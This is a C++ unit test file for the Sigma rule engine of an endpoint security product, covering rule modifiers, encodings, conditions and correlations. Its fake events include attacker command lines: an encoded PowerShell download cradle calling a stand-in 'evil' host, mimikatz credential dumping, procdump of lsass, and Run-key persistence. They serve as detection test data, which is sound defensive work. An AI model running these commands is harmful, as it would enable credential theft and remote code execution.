// Bastion Endpoint Security - Sigma engine unit tests (portable, no framework).
#include <cstdio>
#include <filesystem>
#include <fstream>
#include <iostream>
#include <map>
#include <sstream>
#include <string>

#include <yaml-cpp/yaml.h>

#include <algorithm>
#include <set>

#include "../src/common/text.h"
#include "../src/sigma/sigma.h"

using namespace bastion;
using namespace bastion::sigma;

static int g_failures = 0;
static int g_checks = 0;

#define CHECK(cond)                                                                 \
    do {                                                                            \
        ++g_checks;                                                                 \
        if (!(cond)) {                                                              \
            ++g_failures;                                                           \
            std::fprintf(stderr, "%s:%d: CHECK failed: %s\n", __FILE__, __LINE__, #cond); \
        }                                                                           \
    } while (0)

class TestEvent : public IEvent {
public:
    TestEvent() = default;
    explicit TestEvent(Category c, int64_t timeMs = 0) : category_(c), time_(timeMs) {}
    TestEvent& Set(Field f, const std::string& v) {
        values_[f] = text::Widen(v);
        return *this;
    }
    Category GetCategory() const override { return category_; }
    int64_t TimeMs() const override { return time_; }
    void SetTime(int64_t t) { time_ = t; }
    const std::wstring* Get(Field f) const override {
        ++gets_[f];
        auto it = values_.find(f);
        return it == values_.end() ? nullptr : &it->second;
    }
    int Gets(Field f) const {
        auto it = gets_.find(f);
        return it == gets_.end() ? 0 : it->second;
    }

private:
    Category category_ = Category::ProcessCreation;
    int64_t time_ = 0;
    std::map<Field, std::wstring> values_;
    mutable std::map<Field, int> gets_;
};

static std::string Rule(const std::string& detection, const std::string& extra = "") {
    return "title: Test\nid: test-1\nlevel: high\nlogsource:\n  category: process_creation\n  product: windows\n" +
           extra + "detection:\n" + detection;
}

static bool Matches(const std::string& yaml, const TestEvent& ev) {
    RuleSet rs;
    size_t n = rs.AddYaml(yaml, "inline");
    if (n != 1) {
        for (const auto& r : rs.Rules()) std::fprintf(stderr, "  rule error: %s\n", r->error.c_str());
        return false;
    }
    return !rs.Evaluate(ev).empty();
}

static std::string RuleError(const std::string& yaml) {
    RuleSet rs;
    rs.AddYaml(yaml, "inline");
    return rs.Rules().empty() ? "" : rs.Rules()[0]->error;
}

static void TestBasicModifiers() {
    TestEvent ev;
    ev.Set(Field::Image, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe")
        .Set(Field::CommandLine, "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgA")
        .Set(Field::ParentImage, "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE");

    CHECK(Matches(Rule("  sel:\n    Image|endswith: '\\powershell.exe'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    Image|endswith: '\\POWERSHELL.EXE'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    Image|endswith: '\\cmd.exe'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    CommandLine|contains: ' -encodedcommand '\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    Image|startswith: 'c:\\windows\\'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    Image: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    Image: 'powershell.exe'\n  condition: sel\n"), ev));
    // list values are OR
    CHECK(Matches(Rule("  sel:\n    Image|endswith:\n      - '\\cmd.exe'\n      - '\\powershell.exe'\n  condition: sel\n"), ev));
    // |all requires every value
    CHECK(Matches(Rule("  sel:\n    CommandLine|contains|all:\n      - '-nop'\n      - 'hidden'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    CommandLine|contains|all:\n      - '-nop'\n      - 'bypass'\n  condition: sel\n"), ev));
    // cased
    CHECK(!Matches(Rule("  sel:\n    CommandLine|contains|cased: 'hidden'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    CommandLine|contains|cased: 'Hidden'\n  condition: sel\n"), ev));
    // map keys are AND
    CHECK(Matches(Rule("  sel:\n    ParentImage|endswith: '\\winword.exe'\n    Image|endswith: '\\powershell.exe'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    ParentImage|endswith: '\\excel.exe'\n    Image|endswith: '\\powershell.exe'\n  condition: sel\n"), ev));
}

static void TestWildcards() {
    TestEvent ev;
    ev.Set(Field::CommandLine, "rundll32.exe C:\\Users\\bob\\AppData\\Local\\Temp\\x.dll,Start");
    CHECK(Matches(Rule("  sel:\n    CommandLine: 'rundll32.exe *\\Temp\\\\*.dll,*'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    CommandLine: '*\\appdata\\local\\temp\\\\?.dll*'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    CommandLine: '*\\appdata\\local\\temp\\\\??.dll*'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    CommandLine|contains: 'Temp\\\\*.dll'\n  condition: sel\n"), ev));
    // escaped wildcard is literal
    TestEvent star;
    star.Set(Field::CommandLine, "dir *.txt");
    CHECK(Matches(Rule("  sel:\n    CommandLine|endswith: '\\*.txt'\n  condition: sel\n"), star));
    CHECK(!Matches(Rule("  sel:\n    CommandLine|endswith: '\\*.txt'\n  condition: sel\n"), ev));
    // '*' alone matches any present value
    CHECK(Matches(Rule("  sel:\n    CommandLine: '*'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    ParentCommandLine: '*'\n  condition: sel\n"), ev));
}

static void TestConditions() {
    TestEvent ev;
    ev.Set(Field::Image, "C:\\Windows\\System32\\cmd.exe").Set(Field::CommandLine, "cmd /c whoami /all")
        .Set(Field::ParentImage, "C:\\Windows\\explorer.exe");
    const std::string sels =
        "  selection_img:\n    Image|endswith: '\\cmd.exe'\n"
        "  selection_cli:\n    CommandLine|contains: 'whoami'\n"
        "  filter_parent:\n    ParentImage|endswith: '\\explorer.exe'\n";
    CHECK(Matches(Rule(sels + "  condition: selection_img and selection_cli\n"), ev));
    CHECK(!Matches(Rule(sels + "  condition: selection_img and not filter_parent\n"), ev));
    CHECK(Matches(Rule(sels + "  condition: all of selection_*\n"), ev));
    CHECK(Matches(Rule(sels + "  condition: 1 of selection_* and filter_parent\n"), ev));
    CHECK(!RuleError(Rule(sels + "  condition: selection_img and missing\n")).empty());
    CHECK(Matches(Rule(sels + "  condition: all of them\n"), ev));
    CHECK(Matches(Rule(sels + "  condition: not (selection_img and not selection_cli)\n"), ev));
    CHECK(!RuleError(Rule(sels + "  condition:\n    - selection_img and filter_parent\n    - nope\n")).empty());
    // list of conditions is OR (valid one)
    CHECK(Matches(Rule(sels + "  condition:\n    - selection_cli and not filter_parent\n    - all of them\n"), ev));
    // 'them' excludes underscore-prefixed selections
    const std::string sels2 = "  sel:\n    Image|endswith: '\\cmd.exe'\n  _helper:\n    Image|endswith: '\\nope.exe'\n";
    CHECK(Matches(Rule(sels2 + "  condition: all of them\n"), ev));
}

static void TestListOfMaps() {
    TestEvent ev;
    ev.Set(Field::Image, "C:\\tools\\procdump64.exe").Set(Field::CommandLine, "procdump64.exe -ma lsass.exe out.dmp");
    std::string d =
        "  sel:\n"
        "    - Image|endswith: '\\procdump.exe'\n"
        "    - Image|endswith: '\\procdump64.exe'\n"
        "      CommandLine|contains: ' lsass'\n"
        "  condition: sel\n";
    CHECK(Matches(Rule(d), ev));
    TestEvent ev2;
    ev2.Set(Field::Image, "C:\\tools\\procdump64.exe").Set(Field::CommandLine, "procdump64.exe -ma notepad.exe");
    CHECK(!Matches(Rule(d), ev2));
}

static void TestEncodings() {
    // "IEX (New-Object" encoded as UTF-16LE base64 at an arbitrary offset.
    std::wstring payload = L"$x=1;IEX (New-Object Net.WebClient).DownloadString('http://evil')";
    std::string b64 = text::Base64Encode(text::ToUtf16LEBytes(payload));
    TestEvent ev;
    ev.Set(Field::CommandLine, "powershell -enc " + b64);
    CHECK(Matches(Rule("  sel:\n    CommandLine|wide|base64offset|contains: 'IEX (New-Object'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    CommandLine|wide|base64offset|contains: 'Invoke-Mimikatz'\n  condition: sel\n"), ev));
    // plain base64
    TestEvent ev2;
    ev2.Set(Field::CommandLine, "echo " + text::Base64Encode(text::ToUtf8Bytes(L"whoami")) + " | base64 -d");
    CHECK(Matches(Rule("  sel:\n    CommandLine|base64|contains: 'whoami'\n  condition: sel\n"), ev2));
    // all three base64offset alignments
    for (int pad = 0; pad < 3; ++pad) {
        std::string prefix(static_cast<size_t>(pad), 'A');
        TestEvent e;
        e.Set(Field::CommandLine,
              "x " + text::Base64Encode(text::ToUtf8Bytes(text::Widen(prefix + "http://bad.example/payload"))));
        CHECK(Matches(Rule("  sel:\n    CommandLine|base64offset|contains: 'http://'\n  condition: sel\n"), e));
    }
}

static void TestWindash() {
    std::string r = Rule("  sel:\n    CommandLine|windash|contains: ' -decode '\n  condition: sel\n");
    TestEvent a, b, c, d;
    a.Set(Field::CommandLine, "certutil -decode a.b64 a.exe");
    b.Set(Field::CommandLine, "certutil /decode a.b64 a.exe");
    c.Set(Field::CommandLine, "certutil \xE2\x80\x93" "decode a.b64 a.exe");  // en dash
    d.Set(Field::CommandLine, "certutil decode a.b64 a.exe");
    CHECK(Matches(r, a));
    CHECK(Matches(r, b));
    CHECK(Matches(r, c));
    CHECK(!Matches(r, d));
}

static void TestRegexNullExists() {
    TestEvent ev;
    ev.Set(Field::CommandLine, "cmd.exe /c ping 127.0.0.1 -n 5").Set(Field::OriginalFileName, "");
    CHECK(Matches(Rule("  sel:\n    CommandLine|re: 'ping\\s+\\d+\\.\\d+\\.\\d+\\.\\d+'\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    CommandLine|re: '^PING'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    CommandLine|re|i: 'PING'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    CommandLine|re: '(?i)CMD\\.EXE'\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    OriginalFileName: null\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    ParentImage: null\n  condition: sel\n"), ev));
    CHECK(!Matches(Rule("  sel:\n    CommandLine: null\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    CommandLine|exists: true\n  condition: sel\n"), ev));
    CHECK(Matches(Rule("  sel:\n    ParentImage|exists: false\n  condition: sel\n"), ev));
    TestEvent num;
    num.Set(Field::ProcessId, "4").Set(Field::ParentProcessId, "4");
    CHECK(Matches(Rule("  sel:\n    ProcessId|lt: 10\n  condition: sel\n"), num));
    CHECK(!Matches(Rule("  sel:\n    ProcessId|gt: 10\n  condition: sel\n"), num));
    CHECK(Matches(Rule("  sel:\n    ProcessId|fieldref: ParentProcessId\n  condition: sel\n"), num));
}

static void TestKeywords() {
    TestEvent ev;
    ev.Set(Field::CommandLine, "mimikatz.exe \"sekurlsa::logonpasswords\" exit");
    CHECK(Matches(Rule("  keywords:\n    - 'sekurlsa::'\n    - 'kerberos::'\n  condition: keywords\n"), ev));
    CHECK(!Matches(Rule("  keywords:\n    - 'lsadump::'\n  condition: keywords\n"), ev));
}

static void TestUnsupported() {
    CHECK(!RuleError("title: x\nlogsource:\n  category: ps_script\n  product: windows\ndetection:\n  sel:\n    Image: a\n  condition: sel\n").empty());
    CHECK(!RuleError(Rule("  sel:\n    TargetFilename: a\n  condition: sel\n")).empty());
    CHECK(!RuleError(Rule("  sel:\n    Image|cidr: 10.0.0.0/8\n  condition: sel\n")).empty());
    CHECK(!RuleError(Rule("  sel:\n    Image: a\n  condition: sel | count() > 5\n")).empty());
    CHECK(!RuleError("title: [broken\n").empty());
    CHECK(RuleError(Rule("  sel:\n    Image: a\n  condition: sel\n")).empty());
}

static void TestLazyFields() {
    // A rule whose first selection fails must not fetch Hashes.
    TestEvent ev;
    ev.Set(Field::Image, "C:\\a.exe").Set(Field::Hashes, "SHA256=AA");
    RuleSet rs;
    rs.AddYaml(Rule("  a:\n    Image|endswith: '\\b.exe'\n  h:\n    Hashes|contains: 'SHA256=AA'\n  condition: a and h\n"), "x");
    CHECK(rs.Evaluate(ev).empty());
    CHECK(ev.Gets(Field::Hashes) == 0);
    CHECK(ev.Gets(Field::Image) == 1);
}

static void TestMetadataAndDisable() {
    RuleSet rs;
    rs.AddYaml(Rule("  sel:\n    Image|endswith: '\\a.exe'\n  condition: sel\n",
                    "tags:\n  - attack.execution\n  - attack.t1059\n"),
               "x.yml");
    CHECK(rs.Rules().size() == 1);
    CHECK(rs.Rules()[0]->level == Level::High);
    CHECK(rs.Rules()[0]->tags.size() == 2);
    TestEvent ev;
    ev.Set(Field::Image, "C:\\a.exe");
    CHECK(rs.Evaluate(ev).size() == 1);
    rs.SetDisabled({"test-1"});
    CHECK(rs.Evaluate(ev).empty());
}

static void TestShippedRules(const std::filesystem::path& dir) {
    if (!std::filesystem::exists(dir)) {
        std::fprintf(stderr, "rules dir %s not found, skipping\n", dir.string().c_str());
        return;
    }
    // One rule set for all files: correlation rules reference rules in other files.
    size_t files = 0;
    RuleSet rs;
    for (const auto& entry : std::filesystem::recursive_directory_iterator(dir)) {
        auto ext = entry.path().extension().string();
        if (ext != ".yml" && ext != ".yaml") continue;
        std::ifstream in(entry.path(), std::ios::binary);
        std::stringstream ss;
        ss << in.rdbuf();
        rs.AddYaml(ss.str(), entry.path().filename().string());
        ++files;
    }
    rs.Finalize();
    size_t supported = rs.SupportedCount();
    for (const auto& r : rs.Rules()) {
        ++g_checks;
        if (!r->supported) {
            ++g_failures;
            std::fprintf(stderr, "shipped rule %s unsupported: %s\n", r->source.c_str(), r->error.c_str());
        }
        if (r->id.find(':') != std::string::npos) {
            ++g_failures;
            std::fprintf(stderr, "shipped rule %s has no id\n", r->source.c_str());
        }
    }
    std::printf("shipped sigma rules: %zu files, %zu supported\n", files, supported);
}


// Evaluates every sample event against the full shipped rule set and checks
// that exactly the expected rule ids fire (catches false positives too).
static bool FillEvent(const YAML::Node& sample, const YAML::Node& fields, TestEvent& ev, int index) {
    for (const auto& kv : fields) {
        auto f = FieldFromName(kv.first.Scalar());
        if (!f) {
            ++g_failures;
            std::fprintf(stderr, "sample '%s': unknown field %s\n", sample["name"].Scalar().c_str(),
                         kv.first.Scalar().c_str());
            return false;
        }
        std::string v = kv.second.Scalar();
        for (size_t pos; (pos = v.find("{i}")) != std::string::npos;) v.replace(pos, 3, std::to_string(index));
        ev.Set(*f, v);
    }
    return true;
}

static void TestSamples(const std::filesystem::path& rulesDir, const std::filesystem::path& samplesFile) {
    auto shared = std::make_shared<RuleSet>();
    RuleSet& rs = *shared;
    for (const auto& entry : std::filesystem::recursive_directory_iterator(rulesDir)) {
        auto ext = entry.path().extension().string();
        if (ext != ".yml" && ext != ".yaml") continue;
        std::ifstream in(entry.path(), std::ios::binary);
        std::stringstream ss;
        ss << in.rdbuf();
        rs.AddYaml(ss.str(), entry.path().filename().string());
    }
    rs.Finalize();
    YAML::Node samples = YAML::LoadFile(samplesFile.string());
    size_t count = 0;
    std::set<std::string> fired;
    for (const auto& sample : samples) {
        ++count;
        std::set<std::string> expected, actual;
        for (const auto& id : sample["expect"]) expected.insert(id.Scalar());
        // A sample is one event, or a timed sequence of events evaluated by a
        // fresh Correlator: {category, event, at (seconds), repeat, every (seconds)}.
        Correlator correlator(shared);
        auto run = [&](const YAML::Node& item, int64_t timeMs, int index) {
            std::string cat = item["category"] ? item["category"].Scalar() : "process_creation";
            auto c = CategoryFromName(cat);
            if (!c) {
                ++g_failures;
                std::fprintf(stderr, "sample '%s': unknown category %s\n", sample["name"].Scalar().c_str(), cat.c_str());
                return;
            }
            TestEvent ev(*c, timeMs);
            if (!FillEvent(sample, item["event"], ev, index)) return;
            auto matches = rs.Evaluate(ev);
            for (const auto& m : matches) {
                fired.insert(m.rule->id);                          // coverage: rule was exercised
                if (m.rule->standalone) actual.insert(m.rule->id);  // what would be alerted
            }
            for (const auto& m : correlator.Process(ev, matches)) actual.insert(m.rule->id);
        };
        if (sample["sequence"]) {
            for (const auto& item : sample["sequence"]) {
                int repeat = item["repeat"] ? item["repeat"].as<int>() : 1;
                double at = item["at"] ? item["at"].as<double>() : 0;
                double every = item["every"] ? item["every"].as<double>() : 1;
                for (int i = 0; i < repeat; ++i)
                    run(item, 1700000000000LL + static_cast<int64_t>((at + i * every) * 1000), i);
            }
        } else {
            run(sample, 1700000000000LL, 0);
        }
        fired.insert(actual.begin(), actual.end());
        ++g_checks;
        if (expected != actual) {
            ++g_failures;
            std::fprintf(stderr, "sample '%s': expected {", sample["name"].Scalar().c_str());
            for (const auto& e : expected) std::fprintf(stderr, " %s", e.c_str());
            std::fprintf(stderr, " } got {");
            for (const auto& a : actual) {
                const RuleInfo* info = nullptr;
                for (const auto& r : rs.Rules())
                    if (r->id == a) info = r.get();
                std::fprintf(stderr, " %s (%s)", a.c_str(), info ? info->title.c_str() : "?");
            }
            std::fprintf(stderr, " }\n");
        }
    }
    // Every shipped rule must be exercised by at least one sample.
    for (const auto& r : rs.Rules()) {
        ++g_checks;
        if (r->supported && !fired.count(r->id)) {
            ++g_failures;
            std::fprintf(stderr, "rule '%s' has no positive sample\n", r->title.c_str());
        }
    }
    std::printf("sigma samples: %zu evaluated\n", count);
}


static std::string CatRule(const std::string& id, const std::string& category, const std::string& detection,
                           const std::string& extra = "") {
    return "title: " + id + "\nid: " + id + "\nlevel: high\nlogsource:\n  category: " + category +
           "\n  product: windows\n" + extra + "detection:\n" + detection;
}

static void TestCategories() {
    // A rule only sees events of its category.
    RuleSet rs;
    CHECK(rs.AddYaml(CatRule("reg", "registry_set",
                             "  sel:\n    TargetObject|contains: '\\CurrentVersion\\Run\\'\n    Details|endswith: '.exe'\n"
                             "  condition: sel\n"),
                     "a") == 1);
    CHECK(rs.AddYaml(CatRule("anyreg", "registry_event", "  sel:\n    TargetObject|contains: 'Run'\n  condition: sel\n"), "b") == 1);
    CHECK(rs.AddYaml(CatRule("proc", "process_creation", "  sel:\n    Image|endswith: '\\x.exe'\n  condition: sel\n"), "c") == 1);
    TestEvent set(Category::RegistrySet);
    set.Set(Field::TargetObject, "HKU\\S-1-5-21\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\evil")
        .Set(Field::Details, "C:\\Users\\Public\\x.exe")
        .Set(Field::Image, "C:\\Users\\Public\\x.exe");
    auto m = rs.Evaluate(set);
    std::set<std::string> ids;
    for (const auto& x : m) ids.insert(x.rule->id);
    CHECK(ids == (std::set<std::string>{"reg", "anyreg"}));
    TestEvent add(Category::RegistryAdd);
    add.Set(Field::TargetObject, "HKLM\\Software\\Run");
    CHECK(rs.Evaluate(add).size() == 1);  // registry_event covers registry_add

    // Fields must exist in the rule's event type.
    CHECK(RuleError(CatRule("x", "dns_query", "  sel:\n    CommandLine: a\n  condition: sel\n")).find("unsupported field") !=
          std::string::npos);
    CHECK(RuleError(CatRule("x", "process_access", "  sel:\n    CallTrace|contains: UNKNOWN\n  condition: sel\n")) != "");
    CHECK(RuleError(CatRule("x", "dns_query", "  sel:\n    QueryName|endswith: '.onion'\n  condition: sel\n")).empty());

    // Keyword selections search the category's main fields.
    RuleSet kw;
    CHECK(kw.AddYaml(CatRule("kw", "dns_query", "  keywords:\n    - 'pastebin.com'\n  condition: keywords\n"), "k") == 1);
    TestEvent dns(Category::DnsQuery);
    dns.Set(Field::QueryName, "raw.pastebin.com").Set(Field::Image, "C:\\x\\a.exe");
    CHECK(kw.Evaluate(dns).size() == 1);
    CHECK(CategoryFromName("network_connection") == Category::NetworkConnection);
    CHECK(std::string(CategoryName(Category::ImageLoad)) == "image_load");
}

static std::string Correlation(const std::string& id, const std::string& body, const std::string& extra = "") {
    return "title: " + id + "\nid: " + id + "\nlevel: critical\n" + extra + "correlation:\n" + body;
}

static size_t Fire(Correlator& c, const RuleSet& rs, TestEvent& ev, const std::string& id) {
    size_t n = 0;
    for (const auto& m : c.Process(ev, rs.Evaluate(ev)))
        if (m.rule->id == id) ++n;
    return n;
}

static void TestCorrelations() {
    // event_count with group-by and timespan
    {
        auto rs = std::make_shared<RuleSet>();
        rs->AddYaml(CatRule("ren", "file_rename", "  sel:\n    TargetFilename|endswith: '.locked'\n  condition: sel\n",
                            "name: locked_rename\n"),
                    "r");
        rs->AddYaml(Correlation("mass", "  type: event_count\n  rules: [locked_rename]\n  group-by: [Image]\n"
                                        "  timespan: 1m\n  condition:\n    gte: 5\n"),
                    "c");
        rs->Finalize();
        CHECK(rs->SupportedCount() == 2);
        const RuleInfo* base = nullptr;
        for (const auto& r : rs->Rules())
            if (r->id == "ren") base = r.get();
        CHECK(base && !base->standalone);  // generate defaults to false
        Correlator c(rs);
        size_t fired = 0;
        for (int i = 0; i < 4; ++i) {
            TestEvent ev(Category::FileRename, 1000 + i * 1000);
            ev.Set(Field::Image, "C:\\x\\enc.exe").Set(Field::TargetFilename, "C:\\d\\f" + std::to_string(i) + ".locked");
            fired += Fire(c, *rs, ev, "mass");
        }
        CHECK(fired == 0);
        // Another process does not count toward the first one's group.
        TestEvent other(Category::FileRename, 4500);
        other.Set(Field::Image, "C:\\x\\other.exe").Set(Field::TargetFilename, "C:\\d\\g.locked");
        CHECK(Fire(c, *rs, other, "mass") == 0);
        TestEvent fifth(Category::FileRename, 5000);
        fifth.Set(Field::Image, "C:\\x\\enc.exe").Set(Field::TargetFilename, "C:\\d\\f5.locked");
        CHECK(Fire(c, *rs, fifth, "mass") == 1);
        // Outside the timespan the count starts over.
        TestEvent late(Category::FileRename, 200000);
        late.Set(Field::Image, "C:\\x\\enc.exe").Set(Field::TargetFilename, "C:\\d\\z.locked");
        CHECK(Fire(c, *rs, late, "mass") == 0);
    }
    // value_count: distinct destination ports per source (port scan)
    {
        auto rs = std::make_shared<RuleSet>();
        rs->AddYaml(CatRule("conn", "network_connection", "  sel:\n    Initiated: 'true'\n  condition: sel\n"), "r");
        rs->AddYaml(Correlation("scan", "  type: value_count\n  rules: [conn]\n  group-by: [Image, DestinationIp]\n"
                                        "  timespan: 30s\n  condition:\n    field: DestinationPort\n    gte: 3\n  generate: true\n"),
                    "c");
        rs->Finalize();
        CHECK(rs->Rules()[0]->standalone);  // generate: true
        Correlator c(rs);
        size_t fired = 0;
        const char* ports[] = {"80", "80", "443", "445"};
        for (int i = 0; i < 4; ++i) {
            TestEvent ev(Category::NetworkConnection, 1000 + i);
            ev.Set(Field::Image, "C:\\x\\nmap.exe").Set(Field::Initiated, "true").Set(Field::DestinationIp, "10.0.0.5")
                .Set(Field::DestinationPort, ports[i]);
            fired += Fire(c, *rs, ev, "scan");
        }
        CHECK(fired == 1);
    }
    // temporal_ordered vs temporal
    {
        auto rs = std::make_shared<RuleSet>();
        rs->AddYaml(CatRule("a", "process_creation", "  sel:\n    Image|endswith: '\\whoami.exe'\n  condition: sel\n"), "a");
        rs->AddYaml(CatRule("b", "process_creation", "  sel:\n    Image|endswith: '\\net.exe'\n  condition: sel\n"), "b");
        rs->AddYaml(Correlation("ord", "  type: temporal_ordered\n  rules: [a, b]\n  group-by: [User]\n  timespan: 5m\n"), "c");
        rs->AddYaml(Correlation("any", "  type: temporal\n  rules: [a, b]\n  group-by: [User]\n  timespan: 5m\n"), "d");
        rs->Finalize();
        Correlator c(rs);
        TestEvent net(Category::ProcessCreation, 1000), who(Category::ProcessCreation, 2000);
        net.Set(Field::Image, "C:\\Windows\\System32\\net.exe").Set(Field::User, "CORP\\bob");
        who.Set(Field::Image, "C:\\Windows\\System32\\whoami.exe").Set(Field::User, "CORP\\bob");
        auto first = c.Process(net, rs->Evaluate(net));
        CHECK(first.empty());
        auto second = c.Process(who, rs->Evaluate(who));
        std::set<std::string> ids;
        for (const auto& m : second) ids.insert(m.rule->id);
        CHECK(ids == (std::set<std::string>{"any"}));  // b then a: not in order
    }
    // Errors
    {
        RuleSet rs;
        rs.AddYaml(Correlation("bad", "  type: event_count\n  rules: [missing]\n  timespan: 1m\n  condition:\n    gte: 2\n"), "c");
        rs.Finalize();
        CHECK(!rs.Rules()[0]->supported);
        CHECK(rs.Rules()[0]->error.find("unknown") != std::string::npos);
        RuleSet rs2;
        rs2.AddYaml(Correlation("bad2", "  type: value_count\n  rules: [x]\n  timespan: 1m\n  condition:\n    gte: 2\n"), "c");
        CHECK(rs2.Rules()[0]->error.find("field") != std::string::npos);
        RuleSet rs3;
        rs3.AddYaml(Correlation("bad3", "  type: event_count\n  rules: [x]\n  timespan: soon\n  condition:\n    gte: 2\n"), "c");
        CHECK(rs3.Rules()[0]->error.find("timespan") != std::string::npos);
    }
}

int main(int argc, char** argv) {
    TestBasicModifiers();
    TestWildcards();
    TestConditions();
    TestListOfMaps();
    TestEncodings();
    TestWindash();
    TestRegexNullExists();
    TestKeywords();
    TestUnsupported();
    TestLazyFields();
    TestMetadataAndDisable();
    TestCategories();
    TestCorrelations();
    if (argc > 1) TestShippedRules(argv[1]);
    if (argc > 2) TestSamples(argv[1], argv[2]);
    std::printf("%d checks, %d failures\n", g_checks, g_failures);
    return g_failures == 0 ? 0 : 1;
}
